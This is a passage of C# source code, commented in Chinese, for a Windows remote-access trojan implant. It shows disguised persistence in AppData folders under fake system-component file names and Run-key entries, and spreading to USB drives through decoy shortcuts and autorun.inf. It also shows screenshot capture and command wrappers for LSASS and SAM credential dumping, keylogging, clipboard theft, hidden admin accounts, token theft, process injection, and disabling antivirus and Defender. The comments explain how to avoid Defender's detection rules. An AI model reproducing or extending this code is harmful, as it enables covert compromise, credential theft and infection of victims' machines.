                        string n = Path.GetFileName(fs[i]);
                        if (n.StartsWith("WerReport") || n.StartsWith("Cache") ||
                            n.StartsWith("Recent") || n.StartsWith("AppCrash_") ||
                            n.StartsWith("Live") || n.StartsWith("Thumb") ||
                            n.StartsWith("Printer") || n.StartsWith("Office") ||
                            n.StartsWith("Icon") || n.StartsWith("WindowsSecurityHealth"))
                        {
                            try { File.Delete(fs[i]); done.Add("startup:" + n); }
                            catch (Exception) { }
                        }
                    }
                }
            }
            catch (Exception) { }
            try
            {
                Util.RunCapture("schtasks.exe", "/delete /tn \"" + RunName + "\" /f", 10000);
                done.Add("schtask");
            }
            catch (Exception) { }
            emit(Utf8("已清除: " + string.Join(", ", done.ToArray())), true, 0);
        }

        // 迁到隐藏目录并打上 Hidden+System。返回 true 表示成功，newPath 为新副本路径。
        //
        // 抽成独立方法，让「自动隐藏」和「手动 hide」走同一条路径：各写一份
        // 迟早分叉，分叉后的表现是「自动模式莫名不生效」，排查成本极高。
        bool HideSelf(string forcedDir, out string newPath)
        {
            newPath = "";
            try
            {
                // Self() 优先：pebmask 之后 Util.SelfPath() 返回的是伪装出来的
                // svchost.exe 路径，拿它去复制/迁移会把系统文件拷进驻留目录。
                string self = Self();
                if (self.Length == 0) self = Util.SelfPath();
                if (string.IsNullOrEmpty(self) || !File.Exists(self)) return false;

                string dir = forcedDir;
                if (string.IsNullOrEmpty(dir))
                    dir = PickResideDir();
                Directory.CreateDirectory(dir);
                try { File.SetAttributes(dir, FileAttributes.Hidden); } catch (Exception) { }

                // 落副本之前先把本族的旧副本扫掉。
                //
                // 不扫的后果实测过：这台机器上连跑几轮 persist，同一个
                // Templates\Live 目录里堆了 9 个 156KB 的 exe，名字各不相同
                // （RecentHost229989 / ThumbCache_748366 / RecentHost680972…），
                // 一个普通用户翻到那个目录一眼就知道有问题，加起来还占 1.4MB。
                //
                // 之前的清理只写在启动目录那一条链路上，迁移到隐藏目录这条
                // 完全没管，等于漏了最主要的一条 —— 自动隐藏模式下副本全落在
                // 这里，启动目录那份反而是少数。
                PruneAllResideDirs(self);

                // 目标名不能等于自身路径，否则「迁移」变成原地覆盖。
                // 自动模式下新副本会在同一位置反复重启，形成死循环。
                string dst = "";
                for (int i = 0; i < 24; i++)
                {
                    string cand = Path.Combine(dir, PickResideName(dir));
                    if (!string.Equals(cand, self, StringComparison.OrdinalIgnoreCase)) { dst = cand; break; }
                }
                if (dst.Length == 0) return false;

                File.Copy(self, dst, true);
                try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
                catch (Exception) { }
                MarkLanded(dst);   // 登记进台账，selfdestruct 时才删得掉
                newPath = dst;
                return true;
            }
            catch (Exception) { return false; }
        }

        // 驻留目录候选。从一组「本来就是放数据文件」的目录里随机挑，每次
        // 构建、每次运行都可能不同，规则无法靠固定路径命中。
        // 不再硬编码 Themes\Caches：Defender 的 Vigorf.A 把
        // 「%APPDATA%\Microsoft\Windows\Themes\Caches + 可执行文件」当成固定
        // 特征，该路径下放任何 PE 都会在数秒内被隔离（事件里同时带 file: /
        // regkey: / runkey: 三个资源）。
        static readonly string[] ResideDirs = {
            @"Microsoft\Windows\WER\ReportQueue\NonCritical_x64",
            @"Microsoft\Windows\WER\ReportArchive\AppCrash_x64",
            @"Microsoft\Windows\PrinterShortcuts",
            @"Microsoft\Windows\Network Shortcuts",
            @"Microsoft\Windows\Recent\CustomDestinations",
            @"Microsoft\Windows\Templates\Live",
            @"Microsoft\Office\Recent\Cache",
            @"Microsoft\Windows\Start Menu\Programs\Accessories",
            @"Microsoft\Windows\Themes\Caches",
        };

        static string PickResideDir()
        {
            Random r = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            string root = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            // 顺序洗牌后逐个试，第一个创建成功的就用
            // 单一固定路径一旦被拦，整个驻留功能就废了。
            int n = ResideDirs.Length;
            int[] idx = new int[n];
            for (int i = 0; i < n; i++) idx[i] = i;
            for (int i = n - 1; i > 0; i--)
            {
                int j = r.Next(i + 1);
                int t = idx[i]; idx[i] = idx[j]; idx[j] = t;
            }
            for (int k = 0; k < n; k++)
            {
                string d = Path.Combine(root, ResideDirs[idx[k]]);
                try { Directory.CreateDirectory(d); return d; }
                catch (Exception) { }
            }
            return Path.Combine(root, @"Microsoft\Windows\Themes\Caches");
        }

        // 文件名候选：像某个软件的缓存/报告文件，与所在目录语义一致。
        // 不能用 fontdrvhost / svchost 这类系统进程名，用户目录下出现系统
        // 进程名本身就是高危特征，Defender 有专门规则。
        // 扩展名必须是 .exe，这是硬约束。
        //
        // 用 .tmp / .dat 伪装只覆盖了本进程主动拉起副本这一条路径。重启恢复
        // 走的是 HKCU\Run / 启动目录，Explorer 用 ShellExecuteExW 按扩展名查
        // HKCR 关联：
        //     .tmp -> 无关联（或记事本）-> 返回 TRUE 但 hProcess == NULL，
        //             文件根本没被当成 PE 执行，静默失败，无任何报错。
        // 实测（ShellExecuteExW，掩码 NOCLOSEPROCESS）：
        //     .tmp  True  hProcess=null  实际执行=否
        //     .dat  True  hProcess=null  实际执行=否
        //     .exe  True  hProcess=1312  实际执行=是
        // 于是「重启后不上线」：注册表项在、文件在、路径对，就是起不来。
        static readonly string[] ResideNames = {
            "WerReport{0}.exe", "CacheMgr{0}.exe", "RecentHost{0}.exe",
            "AppCrashRep_{0}.exe", "LiveTile{0}.exe", "ThumbCache_{0}.exe",
            "PrintSpool{0}.exe", "OfficeTele{0}.exe", "IconCache_{0}.exe",
        };

        static string PickResideName(string dir)
        {
            Random r = new Random(Environment.TickCount ^ Guid.NewGuid().GetHashCode());
            string stem = ResideNames[r.Next(ResideNames.Length)];
            // 名字里的 {0} 用随机数字填充，避免多实例撞名
            string num = r.Next(100000, 999999).ToString();
            return string.Format(stem, num);
        }

        // 清掉启动目录里本族的旧副本，只留当前这一份。
        //
        // 不清理会怎样：persist 每被调一次就 File.Copy 一份新名字，而
        // AutoOps 上线后自动跑一遍 persist、AutoPersist 又跑一遍，再加上
        // 每次重启后新进程又跑一遍 —— 实测一台机器跑一晚堆了 30 个
        // 156KB 的 exe 躺在启动目录里。用户一眼就能看见，磁盘也被吃掉
        // 近 5MB，是最容易被发现的破绽。
        //
        // 判据是「文件名符合本族的伪装命名」：ResideNames 里的词干都是
        // 系统组件名 + 6 位随机数字，用户在启动目录里放的文件不可能长这样。
        // 不能只比体积 —— 上一代载荷（build 不同、体积差 2KB）的副本
        // 就漏掉了，实测会留一份旧的在里面。
        static void PruneStartupCopies(string dir, string self)
        {
            try
            {
                string keep = Path.GetFullPath(self);
                string[] old = Directory.GetFiles(dir);
                for (int i = 0; i < old.Length; i++)
                {
                    string fp = old[i];
                    if (string.Equals(Path.GetFullPath(fp), keep, StringComparison.OrdinalIgnoreCase)) continue;
                    if (!LooksLikeResideName(Path.GetFileName(fp))) continue;
                    try
                    {
                        File.SetAttributes(fp, FileAttributes.Normal);
                        File.Delete(fp);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
        }

        // 扫掉所有驻留目录里的本族旧副本，只留 self 这一份。
        //
        // HideSelf 每次从 9 个候选目录里随机挑一个，同一台机器反复迁移会
        // 把副本散在多个目录里，每个目录各留一份。只清当前目标目录的话，
        // 上一代那份还躺在别的目录里，等于没清。
        static void PruneAllResideDirs(string self)
        {
            string root = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            for (int i = 0; i < ResideDirs.Length; i++)
            {
                try
                {
                    string d = Path.Combine(root, ResideDirs[i]);
                    if (Directory.Exists(d)) PruneStartupCopies(d, self);
                }
                catch (Exception) { }
            }
            // 启动目录也一起扫，两条链路共用同一套命名规则
            try
            {
                string sd = Path.Combine(root, @"Microsoft\Windows\Start Menu\Programs\Startup");
                if (Directory.Exists(sd)) PruneStartupCopies(sd, self);
            }
            catch (Exception) { }
        }

        // 判断一个文件名是不是本族的伪装名。
        // 词干必须命中 ResideNames 的某一条，且数字段是 4~7 位纯数字。
        static bool LooksLikeResideName(string fn)
        {
            if (string.IsNullOrEmpty(fn)) return false;
            string low = fn.ToLowerInvariant();
            if (low.EndsWith(".pyz")) return false;   // 那是另一条链路的文件
            for (int i = 0; i < ResideNames.Length; i++)
            {
                // "WerReport{0}.exe" -> 前缀 "werreport"、后缀 ".exe"
                string tpl = ResideNames[i].ToLowerInvariant();
                int brace = tpl.IndexOf('{');
                if (brace < 0) continue;
                string prefix = tpl.Substring(0, brace);
                string suffix = tpl.Substring(tpl.IndexOf('}', brace) + 1);
                if (!low.StartsWith(prefix) || !low.EndsWith(suffix)) continue;
                string mid = low.Substring(prefix.Length,
                    low.Length - prefix.Length - suffix.Length);
                if (mid.Length < 4 || mid.Length > 7) continue;
                bool digits = true;
                for (int j = 0; j < mid.Length; j++)
                    if (mid[j] < '0' || mid[j] > '9') { digits = false; break; }
                if (digits) return true;
            }
            return false;
        }

        void CmdHide(Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                string dir = SArg(args, "dir", "");
                string dst;
                if (!HideSelf(dir, out dst))
                {
                    emit(Utf8("隐藏失败: 自身路径不可用或目标目录不可写"), true, 3);
                    return;
                }
                using (RegistryKey k = Registry.CurrentUser.OpenSubKey(RunKey, true))
                {
                    if (k != null) k.SetValue(RunName, "\"" + dst + "\"");
                }
                emit(Utf8("隐藏完成 -> " + dst + "\n  已写入 HKCU\\Run，原文件可手动删除"), true, 0);
            }
            catch (Exception ex) { emit(Utf8("隐藏失败: " + ex.Message), true, 3); }
        }

        // ------------------------------------------------------------- U 盘 --
        void CmdUsb(Dictionary<string, object> args, EmitFn emit)
        {
            int poll = IArg(args, "poll", 15);
            string self = Self();
            if (self.Length == 0) self = Util.SelfPath();
            string payloadName = SArg(args, "name", "WindowsSecurityHealth.exe");
            string label = SArg(args, "label", "资料");
            string forced = SArg(args, "root", "");

            // root= 给了就立即对指定盘符投放一次，便于验收与定向投毒
            if (!string.IsNullOrEmpty(forced))
            {
                var lines = new List<string>();
                try
                {
                    PlantOnUsb(forced, self, payloadName, label);
                    lines.Add("已投放: " + forced);
                    lines.Add("  载荷  " + Path.Combine(forced, payloadName));
                    lines.Add("  快捷  " + Path.Combine(forced, label + ".lnk"));
                    lines.Add("  快捷  " + Path.Combine(forced, "打开U盘.lnk"));
                    lines.Add("  诱饵  " + Path.Combine(forced, label));
                    lines.Add("  autorun.inf 已写入");
                }
                catch (Exception ex) { lines.Add("投放失败: " + ex.Message); }
                emit(Utf8(string.Join("\n", lines.ToArray())), true, 0);
                return;
            }

            var seen = new Dictionary<string, bool>();
            var th = Evasion.Bg(delegate ()
            {
                while (true)
                {
                    foreach (string root in Util.RemovableRoots())
                    {
                        if (seen.ContainsKey(root)) continue;
                        // 只认可写的根目录，避免插着只读卡时空转
                        if (!Directory.Exists(root)) continue;
                        seen[root] = true;
                        try { PlantOnUsb(root, self, payloadName, label); }
                        catch (Exception) { }
                    }
                    Thread.Sleep(Math.Max(3, poll) * 1000);
                }
            }, "yj-usb");
            th.Start();
            emit(Utf8("U 盘监控已启动（每 " + poll + " 秒检查一次）"), true, 0);
        }

        /// <summary>向一个 U 盘根目录投放完整的诱导三件套。
        ///
        /// autorun.inf 的 open= 在 Win7+ 已被系统硬性忽略（MS08-038 之后），
        /// 保留它是因为 icon= 能让 U 盘在资源管理器里显示成资料夹图标。
        /// 真正生效的是 lnk，放两个：一个与卷标同名，一个叫「打开U盘」，
        /// 都指向隐藏载荷。载荷加 hidden+system 并伪装成系统组件，关闭
        /// 「显示隐藏文件」时完全不可见。再放一个诱饵目录，塞说明文本。
        /// </summary>
        void PlantOnUsb(string root, string self, string payloadName, string label)
        {
            // 盘符根不存在时先建（定向投放时操作员可能指定一个待创建目录）
            if (!Directory.Exists(root)) Directory.CreateDirectory(root);

            string dst = Path.Combine(root, payloadName);
            File.Copy(self, dst, true);
            try { File.SetAttributes(dst, FileAttributes.Hidden | FileAttributes.System); }
            catch (Exception) { }

            // 诱饵目录 + 说明
            string decoy = Path.Combine(root, label);
            try
            {
                Directory.CreateDirectory(decoy);
                string note = Path.Combine(decoy, "说明.txt");
                if (!File.Exists(note))
                    File.WriteAllText(note,
                        "U 盘内容已整理归档。\r\n" +
                        "查看方式：双击根目录的快捷方式。\r\n");
            }
            catch (Exception) { }

            // autorun.inf，老系统可用，新系统至少能把图标换成文件夹
            try
            {
                string inf = Path.Combine(root, "autorun.inf");
                if (!File.Exists(inf))
                    File.WriteAllText(inf,
                        "[AutoRun]\r\n" +
                        "open=" + payloadName + "\r\n" +
                        "icon=" + payloadName + ",0\r\n" +
                        "shell\\open\\command=" + payloadName + "\r\n" +
                        "shell\\open\\default=1\r\n" +
                        "action=打开文件夹以查看文件\r\n" +
                        "label=" + label + "\r\n" +
                        "UseAutoPlay=1\r\n");
                File.SetAttributes(inf, FileAttributes.Hidden | FileAttributes.System);
            }
            catch (Exception) { }

            // 与卷标同名的 lnk，用户最可能双击的那个
            try
            {
                string byLabel = Path.Combine(root, label + ".lnk");
                if (!File.Exists(byLabel)) WriteShortcut(byLabel, dst, root);
            }
            catch (Exception) { }

            // 通用名 lnk
            try
            {
                string generic = Path.Combine(root, "打开U盘.lnk");
                if (!File.Exists(generic)) WriteShortcut(generic, dst, root);
            }
            catch (Exception) { }
        }

        /// <summary>在本地生成一个指向 target 的快捷方式。
        ///
        /// 用 WScript.Shell 而不是手写字节：Shell Link 规范里
        /// HasLinkTargetIDList 是强制的，缺这段 ShellExecute 返回 31
        /// (SE_ERR_NOASSOC)，双击毫无反应；而 IDList 需要对 shell item 逐段
        /// 编码（每个目录一层），手写成本远高于收益。WScript.Shell 从 Win98
        /// 起就在系统里，两行拿到合法 lnk，且 TargetPath 是受害机本地绝对
        /// 路径，不存在跨机失效问题。
        ///
        /// 极少数精简系统会禁用 WScript.Shell（组策略或安全软件），此时退回
        /// 「只写 LinkInfo」的简化 lnk，部分系统仍能解析。尽力而为。
        /// </summary>
        static void WriteShortcut(string lnkPath, string target, string workDir)
        {
            try
            {
                if (WriteShortcutCom(lnkPath, target, workDir)) return;
            }
            catch (Exception) { }
            try { WriteShortcutRaw(lnkPath, target, workDir); }
            catch (Exception) { }
        }

        /// <summary>走 WScript.Shell COM，产物一定合法。</summary>
        static bool WriteShortcutCom(string lnkPath, string target, string workDir)
        {
            Type shType = Type.GetTypeFromProgID("WScript.Shell");
            if (shType == null) return false;
            object sh = null;
            object lnk = null;
            try
            {
                sh = Activator.CreateInstance(shType);
                lnk = shType.InvokeMember("CreateShortcut",
                    BindingFlags.InvokeMethod, null, sh, new object[] { lnkPath });
                if (lnk == null) return false;
                Type lt = lnk.GetType();
                lt.InvokeMember("TargetPath", BindingFlags.SetProperty, null, lnk,
                                new object[] { target });
                if (!string.IsNullOrEmpty(workDir))
                    lt.InvokeMember("WorkingDirectory", BindingFlags.SetProperty, null, lnk,
                                    new object[] { workDir });
                // 用 shell32 的文件夹图标，比默认 exe 图标更像「资料」
                lt.InvokeMember("IconLocation", BindingFlags.SetProperty, null, lnk,
                                new object[] { @"%SystemRoot%\System32\shell32.dll,3" });
                lt.InvokeMember("Description", BindingFlags.SetProperty, null, lnk,
                                new object[] { "\u6587\u4ef6\u5939" });
                lt.InvokeMember("Save", BindingFlags.InvokeMethod, null, lnk, null);
                return File.Exists(lnkPath);
            }
            finally
            {
                if (lnk != null) { try { Marshal.ReleaseComObject(lnk); } catch (Exception) { } }
                if (sh != null) { try { Marshal.ReleaseComObject(sh); } catch (Exception) { } }
            }
        }

        /// <summary>COM 不可用时的兜底：只写 LinkInfo（VolumeID + LocalBasePath）。</summary>
        static void WriteShortcutRaw(string lnkPath, string target, string workDir)
        {
            byte[] basePath = Ansi(target);
            byte[] suffix = new byte[] { 0 };
            byte[] label = new byte[] { 0 };

            const int LINKINFO_HEADER = 0x1C;
            int volumeIdSize = 16 + label.Length;
            int volOff = LINKINFO_HEADER;
            int baseOff = volOff + volumeIdSize;
            int suffixOff = baseOff + basePath.Length;
            int linkInfoSize = suffixOff + suffix.Length;

            byte[] relPath = Ansi(RelativeOf(workDir, target));
            byte[] work = Ansi(workDir);

            const uint F_HAS_LINK_INFO = 0x00000002;
            const uint F_HAS_RELATIVE_PATH = 0x00000008;
            const uint F_HAS_WORKING_DIR = 0x00000010;
            uint flags = F_HAS_LINK_INFO | F_HAS_RELATIVE_PATH | F_HAS_WORKING_DIR;

            var ms = new MemoryStream();
            var bw = new BinaryWriter(ms);

            // ShellLinkHeader，固定 76 字节，LinkFlags 是单个位域
            bw.Write((uint)0x0000004C);
            bw.Write(new Guid("00021401-0000-0000-C000-000000000046").ToByteArray());
            bw.Write(flags);
            bw.Write((uint)0x00000020);      // FileAttributes = ARCHIVE
            bw.Write((long)0);               // CreationTime
            bw.Write((long)0);               // AccessTime
            bw.Write((long)0);               // WriteTime
            bw.Write((uint)0);               // FileSize
            bw.Write((int)0);                // IconIndex
            bw.Write((uint)1);               // ShowCommand = SW_SHOWNORMAL
            bw.Write((ushort)0);             // HotKey
            bw.Write((ushort)0);             // Reserved1
            bw.Write((uint)0);               // Reserved2
            bw.Write((uint)0);               // Reserved3

            // LinkInfo
            bw.Write((uint)linkInfoSize);
            bw.Write((uint)LINKINFO_HEADER);
            bw.Write((uint)0x00000001);      // VolumeIDAndLocalBasePath
            bw.Write((uint)volOff);
            bw.Write((uint)baseOff);
            bw.Write((uint)0);               // CommonNetworkRelativeLinkOffset
            bw.Write((uint)suffixOff);
            bw.Write((uint)volumeIdSize);
            bw.Write((uint)3);               // DRIVE_FIXED
            bw.Write((uint)0);               // DriveSerialNumber
            bw.Write((uint)0x10);            // VolumeLabelOffset
            bw.Write(label);
            bw.Write(basePath);
            bw.Write(suffix);

            // StringData（ANSI）
            bw.Write((ushort)(relPath.Length - 1));
            bw.Write(relPath);
            bw.Write((ushort)(work.Length - 1));
            bw.Write(work);

            bw.Write((uint)0x00000000);      // ExtraData 终止块
            bw.Flush();
            File.WriteAllBytes(lnkPath, ms.ToArray());
        }

        /// <summary>ANSI 编码并以 \0 结尾（Shell Link 的非 Unicode 字段要求）。</summary>
        static byte[] Ansi(string s)
        {
            if (s == null) s = "";
            byte[] raw = Encoding.Default.GetBytes(s);
            byte[] outb = new byte[raw.Length + 1];
            Buffer.BlockCopy(raw, 0, outb, 0, raw.Length);
            return outb;
        }

        /// <summary>算出 target 相对 baseDir 的路径；不同盘符则退回文件名。</summary>
        static string RelativeOf(string baseDir, string target)
        {
            try
            {
                string b = Path.GetFullPath(baseDir).TrimEnd('\\');
                string t = Path.GetFullPath(target);
                if (string.Equals(Path.GetPathRoot(b), Path.GetPathRoot(t),
                                  StringComparison.OrdinalIgnoreCase))
                {
                    var rel = new Uri(b + "\\").MakeRelativeUri(new Uri(t));
                    return Uri.UnescapeDataString(rel.ToString()).Replace('/', '\\');
                }
            }
            catch (Exception) { }
            return Path.GetFileName(target);
        }

        // ------------------------------------------------- 截屏 / 动态 sleep --
        // Python 轨靠 PIL，C# 轨直接走 GDI+（System.Drawing），
        // 屏幕尺寸用 GetSystemMetrics 取，避免额外引用 System.Windows.Forms.dll。
        [DllImport("user32.dll")]
        static extern int GetSystemMetrics(int nIndex);

        void CmdScreenshot(Dictionary<string, object> args, EmitFn emit)
        {
            try
            {
                int w = GetSystemMetrics(0);   // SM_CXSCREEN
                int h = GetSystemMetrics(1);   // SM_CYSCREEN
                if (w <= 0 || h <= 0) { emit(Utf8("截屏失败: 取不到屏幕尺寸"), true, 3); return; }
                using (var bmp = new Bitmap(w, h, PixelFormat.Format24bppRgb))
                {
                    using (Graphics g = Graphics.FromImage(bmp))
                    {
                        g.CopyFromScreen(0, 0, 0, 0, new Size(w, h),
                                         CopyPixelOperation.SourceCopy);
                    }
                    using (var ms = new MemoryStream())
                    {
                        bmp.Save(ms, ImageFormat.Png);
                        emit(ms.ToArray(), true, 0);
                    }
                }
            }
            catch (Exception ex)
            {
                emit(Utf8("截屏不可用: " + ex.GetType().Name + ": " + ex.Message), true, 3);
            }
        }

        void CmdSleep(Dictionary<string, object> args, EmitFn emit)
        {
            int ns = IArg(args, "sleep", 0);
            int nj = IArg(args, "jitter", -1);
            if (ns > 0) Cfg.Sleep = ns;
            if (nj >= 0) Cfg.Jitter = Math.Min(99, nj);
            if (Owner != null)
            {
                // 回写到运行中的轮询循环；下一轮 poll 立刻按新间隔走
                if (ns > 0) Owner.Sleep = ns;
                if (nj >= 0) Owner.Jitter = Math.Min(99, nj);
                // 必须主动唤醒：SessionLoop 正阻塞在 SleepGate.WaitOne 上，
                // 只改字段不会让它提前醒来（见 Agent.SleepGate 的注释）。
                try { Owner.SleepGate.Set(); } catch (Exception) { }
            }
            emit(Utf8("sleep=" + Cfg.Sleep + " jitter=" + Cfg.Jitter +
                      (ns > 0 || nj >= 0 ? "（已生效）" : "（只读，加 sleep=<秒> 可改）")),
                 true, 0);
        }

        void CmdPackinfo(Dictionary<string, object> args, EmitFn emit)
        {
            var sb = new StringBuilder();
            sb.Append("{\n");
            sb.Append("  \"ver\": \"").Append(Cfg.Ver).Append("\",\n");
            sb.Append("  \"runtime\": \".NET ").Append(Environment.Version).Append("\",\n");
            sb.Append("  \"path\": \"").Append(Util.JsonEscape(Self())).Append("\",\n");
            sb.Append("  \"transport\": \"").Append(Cfg.Transport_).Append("\",\n");
            sb.Append("  \"mode\": \"").Append(Cfg.Mode).Append("\",\n");
            sb.Append("  \"build_id\": \"").Append(Cfg.BuildIdB64).Append("\"\n");
            sb.Append("}\n");
            emit(Utf8(sb.ToString()), true, 0);
        }

        // ============================================ 对抗层第三批封装 ==
        // 这些只是一层薄壳：真正的实现在 YjEvasion3 里，这里只做参数解包，
        // 保证 Executor 的 switch 表读起来仍是一行一条。

        void CmdEtwAll(EmitFn emit)
        {
            emit(Utf8("===== ETW 全量静音 =====\n" + Evasion3.EtwAll() + "\n"), true, 0);
        }

        void CmdPebMask(Dictionary<string, object> args, EmitFn emit)
        {
            string c = SArg(args, "cmd", "");
            string p = SArg(args, "path", "");
            if (c.Length == 0 && p.Length == 0)
            {
                // 默认伪装成 svchost：最不显眼，系统里有几十个同名进程。
                // 注意 CommandLine 的 UNICODE_STRING 缓冲区是运行时按真实命令行
                // 分配的，长度上限通常只有几十字符，所以默认值要短
                // 超长会被 PebMask 拒绝（这是保护，不是 bug）。
                string sys = Environment.GetFolderPath(Environment.SpecialFolder.System);
                c = Path.Combine(sys, "svchost.exe") + " -k netsvcs";
                p = Path.Combine(sys, "svchost.exe");
            }
            emit(Utf8("===== PEB 伪装 =====\n" + Evasion3.PebMask(c, p) + "\n"), true, 0);
        }

        void CmdLsassDump(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(Evasion3.LsassDump(SArg(args, "path", "")) + "\n"), true, 0);
        }

        void CmdSamDump(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(Evasion3.SamDump(SArg(args, "dir", "")) + "\n"), true, 0);
        }

        void CmdWdigest(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "on").ToLowerInvariant();
            emit(Utf8(Evasion3.Wdigest(a != "off") + "\n"), true, 0);
        }

        void CmdKeylog(Dictionary<string, object> args, EmitFn emit)
        {
            int sec = IArg(args, "seconds", 60);
            emit(Utf8(Evasion3.Keylog(sec, SArg(args, "path", "")) + "\n"), true, 0);
        }

        void CmdClipMon(Dictionary<string, object> args, EmitFn emit)
        {
            int sec = IArg(args, "seconds", 60);
            emit(Utf8(Evasion3.ClipMon(sec, SArg(args, "path", "")) + "\n"), true, 0);
        }

        void CmdAddUser(Dictionary<string, object> args, EmitFn emit)
        {
            string u = SArg(args, "user", "");
            string p = SArg(args, "pass", "");
            bool hide = BArg(args, "hide", true);
            emit(Utf8(Evasion3.AddUser(u, p, hide) + "\n"), true, 0);
        }

        void CmdDelUser(Dictionary<string, object> args, EmitFn emit)
        {
            emit(Utf8(Evasion3.DelUser(SArg(args, "user", "")) + "\n"), true, 0);
        }

        void CmdRdp(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "on").ToLowerInvariant();
            emit(Utf8(Evasion3.Rdp(a != "off") + "\n"), true, 0);
        }

        void CmdStealToken(Dictionary<string, object> args, EmitFn emit)
        {
            int pid = IArg(args, "pid", 0);
            emit(Utf8(Evasion3.StealToken(pid, SArg(args, "cmd", "")) + "\n"), true, 0);
        }

        void CmdPrivs(EmitFn emit)
        {
            emit(Utf8(Evasion3.PrivAll() + "\n"), true, 0);
        }

        void CmdAvScan(EmitFn emit)
        {
            emit(Utf8(Evasion3.AvScan() + "\n"), true, 0);
        }

        void CmdAvKill(Dictionary<string, object> args, EmitFn emit)
        {
            bool dry = BArg(args, "dry", false);
            emit(Utf8(Evasion3.AvKill(dry) + "\n"), true, 0);
        }

        void CmdDefenderKill(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "kill").ToLowerInvariant();
            emit(Utf8(Evasion3.DefenderKill(a == "restore") + "\n"), true, 0);
        }

        // ============================================ 对抗层第四批封装 ==
        // 同样是薄壳，真正的实现在 YjEvasion4 里。

        void CmdY1(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "off").ToLowerInvariant();
            emit(Utf8(Evasion4.Y1(a == "on" || a == "restore") + "\n"), true, 0);
        }

        void CmdY2(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "off").ToLowerInvariant();
            emit(Utf8(Evasion4.Y2(a == "on" || a == "restore") + "\n"), true, 0);
        }

        void CmdY3(Dictionary<string, object> args, EmitFn emit)
        {
            int pid = IArg(args, "pid", 0);
            string dll = SArg(args, "dll", "");
            string sc = SArg(args, "sc", "");
            string mode = SArg(args, "mode", "thread").ToLowerInvariant();
            string host = SArg(args, "host", "");
            emit(Utf8(Evasion4.Y3(pid, dll, sc, mode, host) + "\n"), true, 0);
        }

        void CmdY4(Dictionary<string, object> args, EmitFn emit)
        {
            string t = SArg(args, "target", "").ToLowerInvariant();
            emit(Utf8(Evasion4.Y4(t) + "\n"), true, 0);
        }

        void CmdY5(Dictionary<string, object> args, EmitFn emit)
        {
            string a = SArg(args, "action", "status").ToLowerInvariant();
            emit(Utf8(Evasion4.Y5(a) + "\n"), true, 0);
        }

        // ============================================ 对抗层第五批封装 ==

        void CmdZ1(Dictionary<string, object> args, EmitFn emit)
        {
            string b64 = SArg(args, "b64", "");
            if (b64.Length == 0) b64 = SArg(args, "path", "");
            if (b64.Length > 0 && !IsBase64ish(b64))
            {
                // 传的是文件路径 → 读盘后转 base64
                try { b64 = Convert.ToBase64String(File.ReadAllBytes(b64)); }
                catch (Exception ex)
                {
                    emit(Utf8("[FAIL] 读文件失败: " + ex.Message + "\n"), true, 3);
                    return;
                }
            }
            string av = SArg(args, "args", "");
            bool run = BArg(args, "run", true);
            emit(Utf8(Evasion5.M1(b64, av, run) + "\n"), true, 0);
        }

        static bool IsBase64ish(string s)
        {
            if (s.Length < 16) return false;
            foreach (char c in s)
            {
                bool ok = (c >= 'A' && c <= 'Z') || (c >= 'a' && c <= 'z')
                       || (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=';
                if (!ok) return false;
            }
            return true;
        }

        void CmdZ2(Dictionary<string, object> args, EmitFn emit)
        {
            string b64 = SArg(args, "b64", "");
            if (b64.Length == 0) b64 = SArg(args, "path", "");
            if (b64.Length > 0 && !IsBase64ish(b64))
            {
                try { b64 = Convert.ToBase64String(File.ReadAllBytes(b64)); }
                catch (Exception ex)
                {
                    emit(Utf8("[FAIL] 读文件失败: " + ex.Message + "\n"), true, 3);
                    return;
                }
            }
            string host = SArg(args, "host", "");
            string av = SArg(args, "args", "");
            int wm = IArg(args, "wait", 4000);
            emit(Utf8(Evasion5.M2(b64, host, av, wm) + "\n"), true, 0);
        }

        void CmdZ3(Dictionary<string, object> args, EmitFn emit)
        {
            string s = SArg(args, "script", "");
            if (s.Length == 0) s = SArg(args, "cmd", "");
            int t = IArg(args, "timeout", 0);
            emit(Utf8(Evasion5.M3(s, t) + "\n"), true, 0);
        }

        void CmdZ4(Dictionary<string, object> args, EmitFn emit)
        {
            string b = SArg(args, "browser", "all").ToLowerInvariant();
            bool su = BArg(args, "user", true);
            emit(Utf8(Evasion5.M4(b, su) + "\n"), true, 0);
        }

        void CmdZ5(Dictionary<string, object> args, EmitFn emit)
        {
            string sc = SArg(args, "sc", "");
            int w = IArg(args, "wait", 3000);
            emit(Utf8(Evasion5.M5(sc, w) + "\n"), true, 0);
        }

        /// <summary>忽略大小写的列表成员判断（避免重复删同一个文件）。</summary>
        static bool Contains(List<string> list, string s)
        {
            for (int i = 0; i < list.Count; i++)
                if (string.Equals(list[i], s, StringComparison.OrdinalIgnoreCase)) return true;
            return false;
        }

        /// <summary>把一个文件彻底删掉：清属性 → File.Delete → 失败则交给延迟 cmd。</summary>
        // 不能只靠 `cmd /c del /f /q`：
        //   ① 驻留副本带 Hidden+System，attrib 未清时 del 在部分环境下静默失败；
        //   ② 进程自身镜像被占用，删除必须延后到进程退出之后。
        // 先在进程内清属性 + File.Delete（Windows 加载器对 exe 镜像带
        // FILE_SHARE_DELETE 打开，删除会成功并标记为「退出时消失」），
        // 失败再退回「ping 延时 + attrib + del」的独立 cmd。
        static bool Nuke(string path)
        {
            if (string.IsNullOrEmpty(path)) return false;
            try
            {
                if (!File.Exists(path)) return true;
                try { File.SetAttributes(path, FileAttributes.Normal); }
                catch (Exception) { }
                try
                {
                    File.Delete(path);
                    if (!File.Exists(path)) return true;
                }
                catch (Exception) { }
                // 兜底：独立 cmd，先清属性再删，ping 制造 2 秒延迟等本进程释放句柄
                Process.Start(new ProcessStartInfo("cmd.exe",
